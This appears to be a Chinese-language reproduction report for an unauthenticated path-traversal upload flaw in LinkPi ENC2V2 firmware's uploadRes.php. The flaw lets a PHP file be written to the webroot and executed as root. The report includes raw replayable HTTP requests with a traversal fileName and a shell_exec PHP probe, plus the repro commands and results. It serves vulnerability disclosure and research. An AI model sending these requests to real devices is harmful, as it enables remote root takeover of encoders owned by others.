# VULN-uploadres-traversal-rce —— LinkPi ENC2V2 20260930 `uploadRes.php` 未认证上传 `fileName` 路径穿越（写 webroot PHP → root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V2（HiSilicon HI3531DV200，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:490373e93957e23356422c653a6ea8b64831947be936c6b73c407e6cb9bdad9e`）
- 组件：`/link/webflex/link/upd/uploadRes.php`
- 根因：
  - `uploadRes.php` 未鉴权即接受上传；`fileName` 参数直接拼到 `/link/res/` 后作为落盘路径，未拒绝 `../`。
  - 传 `fileName=../webflex/<x>.php` 即可在 webroot 落地 PHP 文件 → php-fpm 以 root 执行。
- 触发：未认证 `POST /link/upd/uploadRes.php`，`fileName=../webflex/lp_uploadres_probe.php` + PHP 内容 → `GET /lp_uploadres_probe.php` → root id。
- 可观察现象（实测）：
  - 返回 `{"success":true,...,"file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php"}`。
  - `GET /lp_uploadres_probe.php` 返回 `VULNPROBE uid=0(root)... REMOTE=192.168.65.1`。
- 证据：`evidence/VULN-uploadres-traversal-rce.pcap`（50 帧，sha256 `1fbb74c8a28a47dc5d498aa915eb30dde880512b2343b33d104bfef7390e14df`）、`poc/VULN-uploadres-traversal-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（`service.json` php/nginx 默认开启，`/link/update`、`/link/res` 存在可写）。触发条件：访问 Web 端口 80；`uploadRes.php` 在 web root 下，nginx 可达。
- 不依赖会话、不依赖 `/link/res/` 是否可列为目录（使用固定 `../webflex/` 相对路径）。
- 不覆盖：同一目录下 `uploadConf.php`（另列 `VULN-uploadconf-tzselect-rce`）、`uploadStorage.php`（只能写 `/root/usb`，且拒绝 `..`，影响较低，未单独出条目）、`uploadPatch.php`。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v2-20260930.zip`（125,911,228 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-enc2v2-20260930.zip`，
  Last-Modified 2026-10-10；需经代理下载）
  - zip sha256：`29dc37e45b6fea0bd84aebe001e07b7ae2de9227a2b1fa3c0865d1503b10f467`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    3971 chunks，337,189,440 字节）sha256：`4d03e030521dbd621fe5a2b8547565da842b6415dc95b3f7167f0cc8a32af388`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 unz/rootfs.raw`（raw 1000 MiB，sha256 `c825a42a3fc455a7af2499e3a0de6a478a78097db42a8338129152e2caeaaa36`）
    → `debugfs -R "rdump / extracted/rootfs" unz/rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`update.bin` 等，未放进镜像。
  - Web 文件核对：`/link/webflex`（499 个文件）与 ENC1 20260930 逐字节一致（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 与 ENC1 逐字节一致。`/link/shell` 与 ENC1 仅 `cron.sh`、`init/chip.sh` 不同
    （及厂商残留 `.swp` 文件名不同）。→ 20 条 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:490373e93957e23356422c653a6ea8b64831947be936c6b73c407e6cb9bdad9e`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 芯片 HI3531DV200（ENC1 为 HI3520DV400），**ARM aarch64**（ENC1 是 ARM32）；
  2. `/link/webflex`（全部 PHP）与 `/usr/nginx/conf` 与 ENC1 逐字节一致 → Web 层 20 条根因原样存在；
  3. **BusyBox v1.30.1**（2020-03-24；ENC1 1.20.2）——`tar` 拒绝 symlink 成员；
  4. PHP 8.0.28（同 ENC1）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **没有 `/link/bin/Monitor`**（`app.sh` 的 `mk_mon_monitor` 对 HI3531DV200 返回空）→ `/RPC6`(7020) 无后端恒 502。
    `VULN-jsonrpc-null-deref-dos` 改打 **`/RPC2` NetManager**（基线 `net.getState`）实测 PASS；
    `/RPC3` PortCtrl、`/RPC5` PTZ、`/RPC7` OLED 的同一空指针路径也手工复现过可崩，未另立条；
  6. `/link/bin` 集合：Encoder、Logger、NetManager、OLED、PTZ、PortCtrl、Scriptor（缺 libQt5Script.so.5，起不来）、
    gdb、mqtt、rtc、sls、frpc、avahi-daemon、dbus-daemon —— 无 Monitor；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
    `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 同 ENC1：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
    `hardware.json`：fac=ENC2，model=ENC2V2，chip=HI3531DV200，`gpio.type`=sysfs、`gpio.mux`=`himm 0x010FF0048 0x1000`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v2_20260930 linkpi-enc2v2:20260930
PORT=$(docker port linkpi_enc2v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadres-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadres-traversal-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /lp_uploadres_probe.php` | 404 |  |
| 30 | `POST /link/upd/uploadRes.php` | 200 |  |
| 43 | `GET /lp_uploadres_probe.php` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-431e43e285367b9a8731ef4f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=f6ef2a6bdc9095e7db3972b90d8aa087; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /lp_uploadres_probe.php` → 404

```http
GET /lp_uploadres_probe.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-431e43e285367b9a8731ef4f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadRes.php`，`fileName=../webflex/lp_uploadres_probe.php`（multipart，写 PHP 到 webroot）

```http
POST /link/upd/uploadRes.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 953
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln6fcca3532918494da55e89ef7502751d
X-Repro-Nonce: RV-431e43e285367b9a8731ef4f
Connection: close

------vuln6fcca3532918494da55e89ef7502751d
Content-Disposition: form-data; name="chunkCount"

1
------vuln6fcca3532918494da55e89ef7502751d
Content-Disposition: form-data; name="chunkIndex"

0
------vuln6fcca3532918494da55e89ef7502751d
Content-Disposition: form-data; name="chunkSize"

85
------vuln6fcca3532918494da55e89ef7502751d
Content-Disposition: form-data; name="fileSize"

85
------vuln6fcca3532918494da55e89ef7502751d
Content-Disposition: form-data; name="fileMd5"

ebbb07a47c73ead9e99ebf08431d2689
------vuln6fcca3532918494da55e89ef7502751d
Content-Disposition: form-data; name="fileName"

../webflex/lp_uploadres_probe.php
------vuln6fcca3532918494da55e89ef7502751d
Content-Disposition: form-data; name="fileBlob"; filename="lp_uploadres_probe.php"
Content-Type: application/x-php

<?php echo 'VULNPROBE ' . shell_exec('id') . ' REMOTE=' . $_SERVER['REMOTE_ADDR']; ?>
------vuln6fcca3532918494da55e89ef7502751d--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"success":true,"done":true,"upload":"0","file":"\/link\/res\/..\/webflex\/lp_uploadres_probe.php","md5":"ebbb07a47c73ead9e99ebf08431d2689"}
```

### 第 4 步：读回：`GET /lp_uploadres_probe.php` → 200，`VULNPROBE uid=0(root) … REMOTE=…`

```http
GET /lp_uploadres_probe.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-431e43e285367b9a8731ef4f
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)
 REMOTE=192.168.65.1
```

## 5. 判定依据（证据）

- `evidence/VULN-uploadres-traversal-rce.pcap`：**50 帧**；sha256 `1fbb74c8a28a47dc5d498aa915eb30dde880512b2343b33d104bfef7390e14df`
- nonce：`RV-431e43e285367b9a8731ef4f`（MANIFEST 同名；PCAP 原始字节出现 **4** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57290`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /lp_uploadres_probe.php is 404 before upload: HTTP 404` |
| PASS | `trigger: POST /link/upd/uploadRes.php accepts fileName=../webflex/lp_uploadres_probe.php: HTTP 200 body='{"success":true,"done":true,"upload":"0","file":"\\/link\\/res\\/..\\/webflex\\/lp_uploadres_probe.php","md5":"ebbb07a47c73ead9e99ebf08431d2689"}'` |
| PASS | `readback: GET /lp_uploadres_probe.php executes id as root: HTTP 200 body='VULNPROBE uid=0(root) gid=0(root) groups=0(root),1001(audio)\n REMOTE=192.168.65.1'` |
| PASS | `source: REMOTE_ADDR is a non-loopback client: REMOTE_ADDR='192.168.65.1'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 向 `/var/spool/cron/crontabs/root` 写 cron 的持久化路径（容器内 crond 未启动）。
- 写入其它目录的副作用。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-uploadres-traversal-rce.md`
